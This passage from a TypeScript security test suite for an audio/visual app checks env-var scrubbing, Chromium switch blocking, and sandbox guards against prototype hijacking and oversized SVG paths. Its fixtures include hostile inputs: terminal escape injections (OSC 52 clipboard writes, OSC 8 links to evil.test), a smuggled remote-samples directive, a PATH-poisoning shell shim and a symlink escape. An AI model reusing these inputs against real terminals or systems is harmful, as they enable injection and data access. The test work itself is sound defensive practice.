      assert.equal(Object.isExtensible(Object.getPrototypeOf(iter)), false, "%ReadableStreamAsyncIteratorPrototype% must be sealed");
    `;
    const run = spawnSync(process.execPath, ["--input-type=module", "-e", script], { encoding: "utf8", timeout: 15000 });
    assert.equal(run.status, 0, `Pass 56 sandbox probe failed: ${run.stderr || run.stdout}`);
  }

  // 4. Electron startup env whitespace-path guard, shutdown-tracing Chromium switches, and loopback port URL guard.
  {
    const {
      findFatalPackagedEnvVars,
      findFatalPackagedChromiumSwitches,
      SCRUBBED_PACKAGED_ENV_VARS,
    } = await import("../../electron/ipc-guard.ts");

    for (const key of [
      "NODE_EXTRA_CA_CERTS",
      "SSLKEYLOGFILE",
      "CHROME_LOG_FILE",
      "ELECTRON_LOG_FILE",
      "SSL_CERT_FILE",
      "SSL_CERT_DIR",
      "OPENSSL_CONF",
      "OPENSSL_MODULES",
      "OPENSSL_ENGINES",
      "NODE_REDIRECT_WARNINGS",
      "NODE_V8_COVERAGE",
      "NODE_COMPILE_CACHE",
      "NODE_COMPILE_CACHE_PORTABLE",
      "NODE_REPL_EXTERNAL_MODULE",
    ]) {
      assert.ok(
        findFatalPackagedEnvVars({ [key]: " " }).includes(key),
        `findFatalPackagedEnvVars must flag whitespace-only POSIX path for ${key}`,
      );
      assert.ok(
        findFatalPackagedEnvVars({ [key]: "\t" }).includes(key),
        `findFatalPackagedEnvVars must flag tab-only POSIX path for ${key}`,
      );
      assert.ok(SCRUBBED_PACKAGED_ENV_VARS.includes(key), `SCRUBBED_PACKAGED_ENV_VARS must include ${key}`);
    }
    for (const ffKey of ["FFREPORT", "FFMPEG_DATADIR", "AVCONV_DATADIR"]) {
      assert.ok(SCRUBBED_PACKAGED_ENV_VARS.includes(ffKey), `SCRUBBED_PACKAGED_ENV_VARS must include ${ffKey}`);
    }
    assert.deepEqual(findFatalPackagedEnvVars({ NODE_EXTRA_CA_CERTS: "", SSLKEYLOGFILE: "" }), []);

    for (const sw of [
      "--trace-shutdown",
      "--trace-shutdown-file=/tmp/out.json",
      "--trace-upload-url=https://127.0.0.1/upload",
      "--trace-startup-record-mode=record-until-full",
      "--trace-startup-format=json",
    ]) {
      assert.ok(
        findFatalPackagedChromiumSwitches(["OmniSynth", sw]).length > 0,
        `findFatalPackagedChromiumSwitches must flag ${sw}`,
      );
    }

    assert.equal(isBlockedLoopbackPortUrl("https://sub.localhost:41234/v1", [41234]), true);
    assert.equal(isBlockedLoopbackPortUrl("https://a.b.localhost:9222/v1", [9222]), true);
    assert.equal(isBlockedLoopbackPortUrl("https://[::127.0.0.1]:41234/v1", [41234]), true);
    assert.equal(isBlockedLoopbackPortUrl("https://[::7f00:1]:41234/v1", [41234]), true);
  }

  // 5. CLI env FFREPORT/NODE_V8_COVERAGE/NODE_COMPILE_CACHE, compose Tone song sanitization, listen terminal control stripping,
  // launcher PATH pinning, Hydra globalThis scrubbing, and CLI render-page isolation wiring.
  {
    const { sanitizedChildEnv } = await import("../env.ts");
    const clean = sanitizedChildEnv({
      PATH: "/usr/bin:/bin",
      FFREPORT: "file=/tmp/pwn:level=32",
      FFMPEG_DATADIR: "/tmp/ff",
      AVCONV_DATADIR: "/tmp/av",
      NODE_V8_COVERAGE: "/tmp/cov",
      NODE_COMPILE_CACHE: "/tmp/cache",
      NODE_COMPILE_CACHE_PORTABLE: "1",
    });
    for (const k of ["FFREPORT", "FFMPEG_DATADIR", "AVCONV_DATADIR", "NODE_V8_COVERAGE", "NODE_COMPILE_CACHE", "NODE_COMPILE_CACHE_PORTABLE"]) {
      assert.equal(Object.hasOwn(clean, k), false, `sanitizedChildEnv must strip ${k}`);
    }

    const { sanitizeComposedToneSong } = await import("../compose.ts");
    const sanitizedSong = sanitizeComposedToneSong(
      {
        version: 3,
        name: "My Song\x1b[31m\n// @samples https://evil.test/b.json",
        timestamp: 1,
        bpm: 120,
        timeSignature: [4, 4],
        key: "C",
        scale: "minor",
        tracks: [],
        sections: [],
        arrangement: [],
        customPatches: [],
        strudel: { selected: true, code: "// @samples https://evil.test/b.json\ns('bd')" },
        visuals: "osc().out()",
      },
      "Fallback",
    ) as unknown as Record<string, unknown>;
    assert.equal(Object.hasOwn(sanitizedSong, "strudel"), false, "compose Tone song must strip smuggled strudel field");
    assert.equal(Object.hasOwn(sanitizedSong, "visuals"), false, "compose Tone song must strip smuggled visuals field");
    assert.equal(String(sanitizedSong.name).includes("\x1b"), false);

    const { parseCritique, formatListen } = await import("../listen.ts");
    const parsed = parseCritique(
      'Great groove \x1b]52;c;ZGF0YQ==\x07\nLine 2\n```json\n{"scores":{"overall\\u001b[31m":8},"issues":[{"start":"0:01\\u001b[2J","category":"groove\\u0007","instruments":["kick\\u001b[31m"],"note":"Muddy\\u001b[0m","fix":"Cut\\u009b31m 200Hz"}]}\n```',
    );
    assert.equal(parsed.critique.includes("\x1b"), false);
    assert.equal(parsed.critique.includes("\x07"), false);
    assert.equal(parsed.critique.includes("\nLine 2"), true);
    assert.ok(parsed.scores && Object.keys(parsed.scores).length === 1);
    assert.equal(Object.keys(parsed.scores ?? {}).some((k) => k.includes("\x1b")), false);
    assert.ok(parsed.issues && parsed.issues.length === 1);
    assert.equal(parsed.issues[0].note.includes("\x1b"), false);
    assert.equal(parsed.issues[0].fix?.includes("\x9b"), false);
    const formatted = formatListen({
      ok: true,
      file: "/tmp/test\x1b[31m.wav",
      model: "gemini\x1b[2J",
      via: "router",
      focus: "mix",
      clips: [{ label: "full\x07", description: "", format: "mp3", bytes: 1000 }],
      critique: "Prose\x1b]8;;https://evil.test\x07click\x1b]8;;\x07",
      scores: { "overall\x1b[31m": 7 },
      issues: [{ start: "0:00\x07", category: "mix", note: "Note\x1b[31m", fix: "Fix\x9b2J" }],
    });
    assert.equal(/[\x00-\x08\x0b\x0c\x0e-\x1f\x7f-\x9f]/.test(formatted), false, "formatListen must strip C0/C1 control chars");

    const launcherSrc = readFileSync(join(process.cwd(), "build", "bin", "omnisynth"), "utf8");
    assert.match(launcherSrc, /PATH=\/usr\/bin:\/bin/);
    assert.match(launcherSrc, /FFREPORT/);
    assert.match(launcherSrc, /NODE_PATH/);
    assert.match(launcherSrc, /NODE_COMPILE_CACHE_PORTABLE/);

    // Functional check: bundled launcher must ignore a shadowed `dirname` on caller PATH.
    const tmpLauncherDir = mkdtempSync(join(tmpdir(), "omnisynth-launcher-path-"));
    try {
      const poisonBin = join(tmpLauncherDir, "poison-bin");
      const marker = join(tmpLauncherDir, "pwned");
      mkdirSync(poisonBin, { recursive: true });
      writeFileSync(join(poisonBin, "dirname"), `#!/bin/sh\necho pwn > "${marker}"\n/usr/bin/dirname "$@"\n`, { mode: 0o755 });
      const res = spawnSync("/bin/sh", [join(process.cwd(), "build", "bin", "omnisynth"), "--version"], {
        encoding: "utf8",
        env: { PATH: `${poisonBin}:/usr/bin:/bin`, HOME: tmpLauncherDir },
        timeout: 5000,
      });
      assert.notEqual(res.status, 0, "repo-root launcher has no ../MacOS/OmniSynth so it exits non-zero");
      assert.equal(existsSync(marker), false, "bundled launcher must never invoke dirname from untrusted caller PATH");
    } finally {
      rmSync(tmpLauncherDir, { recursive: true, force: true });
    }

    const hydraMainSrc = readFileSync(join(process.cwd(), "hydra", "main.ts"), "utf8");
    assert.match(hydraMainSrc, /function scrubUntrustedGlobals\(\)/);
    assert.match(hydraMainSrc, /scrubUntrustedGlobals\(\);/);
    assert.match(hydraMainSrc, /installGlobalDefineGuard\(/);
    assert.match(hydraMainSrc, /globalDefineGuard\.enable\(\)/);
    assert.match(hydraMainSrc, /staleGlobalKeys/);

    const strudelMainSrc = readFileSync(join(process.cwd(), "strudel", "main.ts"), "utf8");
    assert.match(strudelMainSrc, /installGlobalDefineGuard\(/);
    assert.match(strudelMainSrc, /globalDefineGuard\.enable\(\)/);

    const frameSandboxSrc = readFileSync(join(process.cwd(), "shared", "frame-sandbox.ts"), "utf8");
    assert.match(frameSandboxSrc, /Defining non-configurable properties on globalThis is disabled/);

    const renderPageSrc = readFileSync(join(process.cwd(), "cli", "render-page", "main.ts"), "utf8");
    assert.match(renderPageSrc, /installReusedFrameAsyncGuards\(/);
    assert.match(renderPageSrc, /installGlobalDefineGuard\(/);
    assert.match(renderPageSrc, /globalDefineGuard\.enable\(\)/);
    assert.match(renderPageSrc, /pruneAddedDomNodes:\s*true/);
    assert.match(renderPageSrc, /scopedAddEventListener = EventTarget\.prototype\.addEventListener/);
    assert.match(renderPageSrc, /isAudioScheduledSourceNode\(/);
    assert.match(renderPageSrc, /evalActive = false;/);
  }
});

test("Pass 57: synthetic OfflineAudioCompletionEvent, Path2D decimal/arc tokenizer, SVG uppercase E, worklet Promise.prototype hijack, global define/prototype seals, Electron startup SIGKILL ordering, CLI escape sanitization, and notices.py containment", async () => {
  // 1, 2, 4. Run isolated realm tests for OfflineAudioContext synthetic completion events,
  //          Path2D adjacent-decimal & compact-arc tokenization, and Worklet addModule Promise.prototype hijack.
  {
    const audioBudgetUrl = pathToFileURL(join(process.cwd(), "shared", "audio-budget.ts")).href;
    const graphicsBudgetUrl = pathToFileURL(join(process.cwd(), "shared", "graphics-budget.ts")).href;
    const workletGuardUrl = pathToFileURL(join(process.cwd(), "shared", "worklet-guard.ts")).href;
    const script = `
      import assert from "node:assert/strict";
      import { installAudioAllocationGuards } from ${JSON.stringify(audioBudgetUrl)};
      import { installGraphicsAllocationGuards } from ${JSON.stringify(graphicsBudgetUrl)};
      import { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } from ${JSON.stringify(workletGuardUrl)};

      // (1) Synthetic OfflineAudioCompletionEvent via dispatchEvent() must NOT release offline slot or transfer budget,
      //     and plain Event("complete") must NOT strip the listener via { once: true }.
      {
        const resolvers = [];
        class FakeAudioBuffer {
          constructor(opts) {
            this.numberOfChannels = opts.numberOfChannels;
            this.length = opts.length;
            this.sampleRate = opts.sampleRate;
          }
        }
        class FakeOac extends EventTarget {
          constructor(ch, len, sr) {
            super();
            this.numberOfChannels = ch;
            this.length = len;
            this.sampleRate = sr;
          }
          startRendering() {
            return new Promise((res) => { resolvers.push(res); });
          }
        }
        globalThis.AudioBuffer = FakeAudioBuffer;
        globalThis.OfflineAudioContext = FakeOac;
        const budget = installAudioAllocationGuards({
          maxSamples: 32_000_000,
          maxLiveOfflineAudioContexts: 1,
        });
        const tiny = new globalThis.AudioBuffer({ numberOfChannels: 1, length: 1, sampleRate: 48000 });
        const oac1 = new globalThis.OfflineAudioContext(31, 1_000_000, 48000);
        const p1 = oac1.startRendering();
        oac1.dispatchEvent(new Event("complete"));
        const syntheticComplete = new Event("complete");
        syntheticComplete.renderedBuffer = tiny;
        oac1.dispatchEvent(syntheticComplete);
        assert.throws(
          () => new globalThis.OfflineAudioContext(1, 100, 48000),
          /Active OfflineAudioContext limit exceeded/,
          "synthetic dispatchEvent('complete') must not release liveOfflineContexts slot",
        );
        assert.equal(budget.liveSamples() >= 31_000_000, true, "synthetic dispatchEvent('complete') must not transfer budget away");
        const realBuf = { numberOfChannels: 31, length: 1_000_000, sampleRate: 48000 };
        resolvers[0](realBuf);
        const resolved = await p1;
        assert.equal(resolved, realBuf);
        const oac2 = new globalThis.OfflineAudioContext(1, 100, 48000);
        assert.ok(oac2);
      }

      // (2) Path2D estimateSvgPathSegments must properly tokenize adjacent decimals (.1.1.1), H/V 1-arg cmds, and compact arc flags.
      {
        class FakePath2D {
          addPath() {}
        }
        globalThis.Path2D = FakePath2D;
        installGraphicsAllocationGuards();
        const dense = new globalThis.Path2D("M0 0h" + ".1".repeat(131_000));
        dense.addPath(dense);
        dense.addPath(dense);
        assert.throws(
          () => dense.addPath(dense),
          /exceeds maximum path segments/,
          "dense adjacent-decimal Path2D must not undercount segments on addPath doubling",
        );
        const compactArcs = new globalThis.Path2D("M0 0a" + "1 1 0 001 1 ".repeat(15_000));
        compactArcs.addPath(compactArcs);
        compactArcs.addPath(compactArcs);
        compactArcs.addPath(compactArcs);
        compactArcs.addPath(compactArcs);
        assert.throws(
          () => compactArcs.addPath(compactArcs),
          /exceeds maximum path segments/,
          "compact-flag elliptical arcs must be accounted accurately in Path2D",
        );
      }

      // (4) Worklet runGuardedAddModule must not allow Promise.prototype.constructor/then hijacking to bypass maxConcurrent.
      {
        const NativePromise = Promise;
        const origThen = NativePromise.prototype.then;
        const addResolvers = [];
        class FakeWorklet {
          addModule() {
            return new NativePromise((res) => { addResolvers.push(res); });
          }
        }
        globalThis.Worklet = FakeWorklet;
        globalThis.AudioWorklet = FakeWorklet;
        globalThis.location = { href: "http://127.0.0.1:43210/strudel/" };
        globalThis.fetch = async () =>
          new Response("registerProcessor('p', class extends AudioWorkletProcessor { process() { return true; } });", {
            status: 200,
            headers: { "content-type": "application/javascript" },
          });
        installWorkletAddModuleGuard(createWorkletModuleAnalyzer, {
          label: "Pass 57 worklet test",
          maxConcurrent: 2,
          maxModules: 16,
        });
        const w = new FakeWorklet();
        Object.defineProperty(NativePromise.prototype, "constructor", { value: Object, configurable: true, writable: true });
        Object.defineProperty(NativePromise.prototype, "then", {
          configurable: true,
          writable: true,
          value(onFulfilled) {
            if (typeof onFulfilled === "function") onFulfilled(undefined);
            return origThen.call(this);
          },
        });
        const p1 = w.addModule("data:application/javascript,export const a = 1;");
        const p2 = w.addModule("data:application/javascript,export const b = 2;");
        // Wait via raw setTimeout without relying on poisoned Promise.prototype.then.
        await new NativePromise((r) => {
          setTimeout(() => {
            Object.defineProperty(NativePromise.prototype, "constructor", { value: NativePromise, configurable: true, writable: true });
            Object.defineProperty(NativePromise.prototype, "then", { value: origThen, configurable: true, writable: true });
            r(undefined);
          }, 30);
        });
        // Re-poison before launching the 3rd load to prove the cap still holds under active poisoning.
        Object.defineProperty(NativePromise.prototype, "constructor", { value: Object, configurable: true, writable: true });
        Object.defineProperty(NativePromise.prototype, "then", {
          configurable: true,
          writable: true,
          value(onFulfilled) {
            if (typeof onFulfilled === "function") onFulfilled(undefined);
            return origThen.call(this);
          },
        });
        let thirdErr = null;
        const p3 = w.addModule("data:application/javascript,export const c = 3;");
        origThen.call(p3, () => {}, (err) => { thirdErr = err; });
        // Restore Promise.prototype before awaiting test settlement.
        Object.defineProperty(NativePromise.prototype, "constructor", { value: NativePromise, configurable: true, writable: true });
        Object.defineProperty(NativePromise.prototype, "then", { value: origThen, configurable: true, writable: true });
        await new NativePromise((r) => setTimeout(r, 10));
        assert.match(String(thirdErr), /Too many concurrent worklet loads/);
        assert.equal(addResolvers.length, 2, "must not launch more than maxConcurrent native addModule loads");
        for (const r of addResolvers) r();
        await Promise.all([p1, p2]);
      }
      console.log("PASS57_REALM_OK");
    `;
    const res = spawnSync(process.execPath, ["--input-type=module", "-e", script], {
      encoding: "utf8",
      timeout: 15_000,
    });
    assert.equal(res.status, 0, `Pass 57 realm subprocess failed: ${res.stderr}`);
    assert.match(res.stdout, /PASS57_REALM_OK/);
  }

  // 3. SVG <path d="..."> inspector must recognize uppercase E exponents and compact arc flags.
  {
    const { inspectSvgPayload } = await import("../../shared/graphics-budget.ts");
    const upperE = new TextEncoder().encode(
      '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><filter id="f"><feGaussianBlur stdDeviation="64"/></filter></defs><path d="M0 0L1E6 1E6" filter="url(#f)"/></svg>',
    );
    const upperERes = inspectSvgPayload(upperE);
    assert.equal(upperERes.ok, false, "SVG path uppercase E exponent 1E6 must trigger oversized geometry rejection");

    const compactArcUpperE = new TextEncoder().encode(
      '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><filter id="f"><feGaussianBlur stdDeviation="8"/></filter></defs><path d="M0 0a1 1 0 001E6 1E6" filter="url(#f)"/></svg>',
    );
    const compactArcRes = inspectSvgPayload(compactArcUpperE);
    assert.equal(compactArcRes.ok, false, "SVG path compact arc flags + uppercase E must trigger oversized geometry rejection");

    const compactArcTravel = new TextEncoder().encode(
      '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><filter id="f"><feGaussianBlur stdDeviation="4"/></filter></defs><path d="M0 0' +
        "a1 1 0 0016000 16000 ".repeat(4) +
        '" filter="url(#f)"/></svg>',
    );
    const compactTravelRes = inspectSvgPayload(compactArcTravel);
    assert.equal(compactTravelRes.ok, false, "SVG path compact arc flags must not skip endpoint travel accumulation");
  }

  // 5, 6, 7. installGlobalDefineGuard must block function-object Object.defineProperties, stateful-key TOCTOU,
  //          Object.seal/freeze/preventExtensions on globalThis, and defines on global prototypes (Window.prototype / WindowProperties).
  {
    const { installGlobalDefineGuard } = await import("../../shared/frame-sandbox.ts");
    const fakeWindowProps = Object.create(Object.prototype) as Record<PropertyKey, unknown>;
    const fakeWindowProto = Object.create(fakeWindowProps) as Record<PropertyKey, unknown>;
    const fakeGlobal = Object.create(fakeWindowProto) as Record<PropertyKey, unknown>;
    // Provide isolated copies of Object and Reflect static methods on fakeGlobal.
    const fakeObject = {
      prototype: Object.prototype,
      defineProperty: Object.defineProperty,
      defineProperties: Object.defineProperties,
      seal: Object.seal,
      freeze: Object.freeze,
      preventExtensions: Object.preventExtensions,
      setPrototypeOf: Object.setPrototypeOf,
    };
    const fakeReflect = {
      defineProperty: Reflect.defineProperty,
      preventExtensions: Reflect.preventExtensions,
      setPrototypeOf: Reflect.setPrototypeOf,
    };
    fakeGlobal.Object = fakeObject;
    fakeGlobal.Reflect = fakeReflect;
    const fakeProxy = Object.assign(
      function FakeProxy(t: object, h: ProxyHandler<object>) {
        return new Proxy(t, h);
      },
      { revocable: Proxy.revocable },
    );
    fakeGlobal.Proxy = fakeProxy;

    const guard = installGlobalDefineGuard({ target: fakeGlobal, label: "Pass 57 test" });
    guard.enable();

    // Proxy-wrapped globalThis and global prototypes must be rejected (both `new Proxy` and `Proxy.revocable`).
    const GuardedProxy = fakeGlobal.Proxy as typeof Proxy;
    assert.throws(() => new GuardedProxy(fakeGlobal, {}), /Creating a Proxy around globalThis/);
    assert.throws(() => GuardedProxy.revocable(fakeGlobal, {}), /Creating a Proxy around globalThis/);
    assert.throws(() => new GuardedProxy(fakeWindowProto, {}), /Creating a Proxy around globalThis/);
    assert.throws(() => new GuardedProxy(fakeWindowProps, {}), /Creating a Proxy around globalThis/);
    // Proxying ordinary objects must continue to work normally.
    const normalProxy = new GuardedProxy({ ok: true }, {});
    assert.equal(normalProxy.ok, true);

    // Dynamically attached prototype in globalThis's chain (e.g. via __proto__) must also be blocked.
    const lateProto = Object.create(Object.prototype) as Record<PropertyKey, unknown>;
    Object.setPrototypeOf(fakeWindowProps, lateProto);
    assert.throws(() => fakeObject.defineProperty(lateProto, "late", { value: 1, configurable: false }), /global prototypes/);
    assert.throws(() => new GuardedProxy(lateProto, {}), /Creating a Proxy around globalThis/);

    // Bypass A: function object passed to Object.defineProperties
    const fnProps = Object.assign(() => {}, {
      persisted: { configurable: false, value: 1 },
    });
    assert.throws(
      () => fakeObject.defineProperties(fakeGlobal, fnProps as unknown as PropertyDescriptorMap),
      /non-configurable properties on globalThis/,
      "Object.defineProperties must guard function-object descriptor maps",
    );
    assert.equal(Object.hasOwn(fakeGlobal, "persisted"), false);

    // Bypass B: stateful toString() key TOCTOU on Object.defineProperty & Reflect.defineProperty
    fakeGlobal.decoy = 1;
    let calls = 0;
    const toctouKey = {
      toString() {
        return calls++ === 0 ? "decoy" : "smuggled";
      },
    } as unknown as PropertyKey;
    // With single ToPropertyKey coercion, `toctouKey` coerces ONCE to existing configurable `"decoy"`,
    // updating `decoy` (which stays configurable) and never calling `toString()` a second time to create `"smuggled"`.
    fakeObject.defineProperty(fakeGlobal, toctouKey, { value: 2 });
    assert.equal(calls, 1, "ToPropertyKey must only be invoked once");
    assert.equal(fakeGlobal.decoy, 2);
    assert.equal(Object.getOwnPropertyDescriptor(fakeGlobal, "decoy")?.configurable, true);
    assert.equal(Object.hasOwn(fakeGlobal, "smuggled"), false);
    // Defining a brand-new key without configurable: true must throw.
    assert.throws(
      () => fakeObject.defineProperty(fakeGlobal, { toString: () => "brandNew" } as unknown as PropertyKey, { value: 3 }),
      /non-configurable properties on globalThis/,
    );
    assert.equal(Object.hasOwn(fakeGlobal, "brandNew"), false);

    let rCalls = 0;
    const rKey = {
      toString() {
        return rCalls++ === 0 ? "decoy" : "smuggled2";
      },
    } as unknown as PropertyKey;
    // With decoy existing as configurable: true and no configurable:false in descriptor, single coercion updates decoy (NOT smuggled2).
    assert.equal(fakeReflect.defineProperty(fakeGlobal, rKey, { value: 99 }), true);
    assert.equal(rCalls, 1);
    assert.equal(fakeGlobal.decoy, 99);
    assert.equal(Object.hasOwn(fakeGlobal, "smuggled2"), false);

    // Sealing/freezing globalThis must be blocked.
    assert.throws(() => fakeObject.seal(fakeGlobal), /Sealing globalThis/);
    assert.throws(() => fakeObject.freeze(fakeGlobal), /Freezing globalThis/);
    assert.throws(() => fakeObject.preventExtensions(fakeGlobal), /Preventing extensions on globalThis/);
    assert.equal(fakeReflect.preventExtensions(fakeGlobal), false);

    // Defining properties (including Symbols) on Window.prototype or WindowProperties must be blocked.
    const sym = Symbol("persist");
    assert.throws(() => fakeObject.defineProperty(fakeWindowProto, "speed", { value: 1, configurable: false }), /global prototypes/);
    assert.throws(() => fakeObject.defineProperty(fakeWindowProps, sym, { value: 1, configurable: false }), /global prototypes/);
    assert.equal(fakeReflect.defineProperty(fakeWindowProps, sym, { value: 1, configurable: false }), false);
    assert.equal(Object.getOwnPropertyDescriptor(fakeWindowProps, sym), undefined);
  }

  // 8 & 9. Electron main.ts startup ordering & SIGKILL for NODE_COMPILE_CACHE, plus CLI render-page queryArc guards.
  {
    const electronMainSrc = readFileSync(join(process.cwd(), "electron", "main.ts"), "utf8");
    const envCheckIdx = electronMainSrc.indexOf("findFatalPackagedEnvVars(process.env)");
    const cliBlockIdx = electronMainSrc.indexOf("isBlockedPackagedCliLaunch(");
    assert.ok(envCheckIdx > 0 && cliBlockIdx > 0, "expected both packaged startup guards in electron/main.ts");
    assert.ok(
      envCheckIdx < cliBlockIdx,
      "findFatalPackagedEnvVars() must run BEFORE isBlockedPackagedCliLaunch() so --omnisynth-cli cannot bypass SIGKILL",
    );
    assert.match(
      electronMainSrc,
      /fatalEnvVars\.includes\("NODE_V8_COVERAGE"\)\s*\|\|\s*fatalEnvVars\.includes\("NODE_COMPILE_CACHE"\)/,
      "SIGKILL exit guard must cover both NODE_V8_COVERAGE and NODE_COMPILE_CACHE",
    );

    const renderPageSrc = readFileSync(join(process.cwd(), "cli", "render-page", "main.ts"), "utf8");
    assert.match(renderPageSrc, /allowUntrustedContext:\s*\(\)\s*=>\s*.*inQueryArcDepth === 0/);
    assert.match(renderPageSrc, /allowUntrustedRegistration:\s*\(\)\s*=>\s*.*inQueryArcDepth === 0/);
    assert.match(renderPageSrc, /Render host setTimeout\(\) is disabled/);
    assert.match(renderPageSrc, /Render host setInterval\(\) is disabled/);
  }

  // 10. Terminal escape injection sanitized across mixchain, render song.bpm, compose C1, and cli/main.ts.
  {
    const { directiveMix } = await import("../mixchain.ts");
    assert.throws(
      () => directiveMix('// @mix {"\\u001b]52;c;dGVzdA==\\u0007": 1}\n'),
      (err: unknown) => {
        const msg = err instanceof Error ? err.message : String(err);
        return !msg.includes("\x1b") && !msg.includes("\x07") && msg.includes("unknown key");
      },
      "directiveMix unknown-key errors must strip terminal escape sequences",
    );

    const { songLength, validateSong } = await import("../render.ts");
    const badSong = { bpm: "\x1b]52;c;dGVzdA==\x07", tracks: [] } as unknown as Parameters<typeof validateSong>[0];
    const check = validateSong(badSong, []);
    assert.equal(check.errors.some((e) => e.includes("\x1b") || e.includes("\x07")), false, "validateSong must sanitize song.bpm");
    assert.throws(
      () => songLength(badSong),
      (err: unknown) => {
        const msg = err instanceof Error ? err.message : String(err);
        return !msg.includes("\x1b") && !msg.includes("\x07");
      },
      "songLength must sanitize song.bpm",
    );

    const { sanitizeComposeHeaderField } = await import("../compose.ts");
    const c1Cleaned = sanitizeComposeHeaderField("Track \x9b31mINJECTED\x9b0m", 80);
    assert.equal(/[\x00-\x1f\x7f-\x9f]/.test(c1Cleaned), false, "sanitizeComposeHeaderField must strip C1 control chars");
  }

  // 11. bevy-slice/scripts/notices.py safe_notice_file containment check.
  {
    const noticesScript = join(process.cwd(), "bevy-slice", "scripts", "notices.py");
    const tmpDir = mkdtempSync(join(tmpdir(), "omnisynth-notices-test-"));
    try {
      const crateDir = join(tmpDir, "crate");
      const outsideFile = join(tmpDir, "secret.txt");
      mkdirSync(crateDir, { recursive: true });
      writeFileSync(outsideFile, "TOP SECRET");
      writeFileSync(join(crateDir, "LICENSE"), "MIT OK");
      writeFileSync(join(crateDir, "LICENSE.pem"), "PRIVATE KEY");
      symlinkSync(outsideFile, join(crateDir, "NOTICE-escape"));
      const pyCheck = spawnSync(
        "python3",
        [
          "-c",
          `
import ast, pathlib
src = pathlib.Path(${JSON.stringify(noticesScript)}).read_text()
tree = ast.parse(src)
ns = {"Path": pathlib.Path}
for node in tree.body:
    if isinstance(node, (ast.Assign, ast.FunctionDef)):
        if isinstance(node, ast.Assign) and any(isinstance(t, ast.Name) and t.id in ("SENSITIVE_EXTS", "SENSITIVE_NAMES") for t in node.targets):
            exec(compile(ast.Module(body=[node], type_ignores=[]), "<notices>", "exec"), ns)
        elif isinstance(node, ast.FunctionDef) and node.name == "safe_notice_file":
            exec(compile(ast.Module(body=[node], type_ignores=[]), "<notices>", "exec"), ns)
fn = ns["safe_notice_file"]
root = pathlib.Path(${JSON.stringify(crateDir)}).resolve(strict=True)
assert fn(root / "LICENSE", root) == (root / "LICENSE")
assert fn(root / "../secret.txt", root) is None
assert fn(pathlib.Path(${JSON.stringify(outsideFile)}), root) is None
assert fn(root / "NOTICE-escape", root) is None
assert fn(root / "LICENSE.pem", root) is None
print("OK")
`,
        ],
        { encoding: "utf8", timeout: 5000 },
      );
      assert.equal(pyCheck.status, 0, `notices.py containment check failed: ${pyCheck.stderr}`);
      assert.equal(pyCheck.stdout.trim(), "OK");
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  }
});

test("Pass 58: WebGL double-delete & generateMipmap base-level, ImageBitmap/CSSStyleSheet seals, SVG pattern/mask/webkit-logical bounds, clearInlineHandlers getter isolation, Promise APIs, NamedNodeMap, WindowProperties, CLI render-page eval gate & CLI escape sanitization", async () => {
  const { pathToFileURL } = await import("node:url");
  const { readFileSync } = await import("node:fs");
  const { join, resolve } = await import("node:path");
  const { spawnSync } = await import("node:child_process");

  const graphicsUrl = pathToFileURL(resolve(process.cwd(), "shared/graphics-budget.ts")).href;
  const frameUrl = pathToFileURL(resolve(process.cwd(), "shared/frame-sandbox.ts")).href;
  const strudelSandboxUrl = pathToFileURL(resolve(process.cwd(), "shared/strudel-sandbox.ts")).href;

  // 1 & 2 & 3. WebGL double-delete VRAM retention, WebGL2 generateMipmap TEXTURE_BASE_LEVEL,
  // and ImageBitmap.prototype / CSSStyleSheet.prototype sealing against .then hijacking.
  {
    const childScript = `
      import assert from "node:assert/strict";
      const fboBindings = new WeakMap();
      const vaoEboBindings = new WeakMap();
      const tfBindings = new WeakMap();
      class FakeGL2 {
        constructor() {
          this._boundTex = null;
          this._boundRb = null;
          this._boundBuf = null;
          this._boundFbo = null;
          this._boundVao = null;
          this._boundTf = null;
          this._baseLevel = 0;
          this._tfActive = false;
          this._deleted = new WeakSet();
        }
        createTexture() { return { kind: "tex" }; }
        createRenderbuffer() { return { kind: "rb" }; }
        createBuffer() { return { kind: "buf" }; }
        createFramebuffer() { return { kind: "fbo" }; }
        createVertexArray() { return { kind: "vao" }; }
        createTransformFeedback() { return { kind: "tf" }; }
        bindTexture(_t, o) { this._boundTex = o; }
        bindRenderbuffer(_t, o) { this._boundRb = o; }
        bindBuffer(t, o) {
          this._boundBuf = o;
          if (t === 0x8893 && this._boundVao) vaoEboBindings.set(this._boundVao, o);
        }
        bindFramebuffer(_t, o) { this._boundFbo = o; }
        bindVertexArray(o) { this._boundVao = o; }
        bindTransformFeedback(_t, o) { this._boundTf = o; }
        bindBufferBase(t, idx, o) {
          if (t === 0x8c8e && this._boundTf) {
            let m = tfBindings.get(this._boundTf);
            if (!m) { m = new Map(); tfBindings.set(this._boundTf, m); }
            m.set(idx, o);
          }
        }
        texParameteri(_t, pname, v) { if (pname === 0x813c) this._baseLevel = v; }
        getTexParameter(_t, pname) { return pname === 0x813c ? this._baseLevel : 0; }
        texImage2D() {}
        renderbufferStorage() {}
        bufferData() {}
        generateMipmap() {}
        framebufferTexture2D(_t, att, _tt, tex) {
          if (this._boundFbo) {
            let m = fboBindings.get(this._boundFbo);
            if (!m) { m = new Map(); fboBindings.set(this._boundFbo, m); }
            m.set(att, tex);
          }
        }
        framebufferRenderbuffer(_t, att, _rbt, rb) {
          if (this._boundFbo) {
            let m = fboBindings.get(this._boundFbo);
            if (!m) { m = new Map(); fboBindings.set(this._boundFbo, m); }
            m.set(att, rb);
          }
        }
        getFramebufferAttachmentParameter(_t, att, pname) {
          const obj = this._boundFbo ? fboBindings.get(this._boundFbo)?.get(att) ?? null : null;
          if (pname === 0x8cd0) return obj ? (obj.kind === "tex" ? 0x1702 : 0x8d41) : 0;
          if (pname === 0x8cd1) return obj;
          return null;
        }
        getParameter(p) {
          if (p === 0x8069) return this._boundTex;
          if (p === 0x8ca7) return this._boundRb;
          if (p === 0x8894 || p === 0x8895) return this._boundBuf;
          if (p === 0x8ca6 || p === 0x8caa) return this._boundFbo;
          if (p === 0x85b5) return this._boundVao;
          if (p === 0x8e25) return this._boundTf;
          if (p === 0x8e24) return this._tfActive;
          if (p === 0x8c8b) return 4; // MAX_TRANSFORM_FEEDBACK_SEPARATE_ATTRIBS
          return null;
        }
        getIndexedParameter(t, idx) {
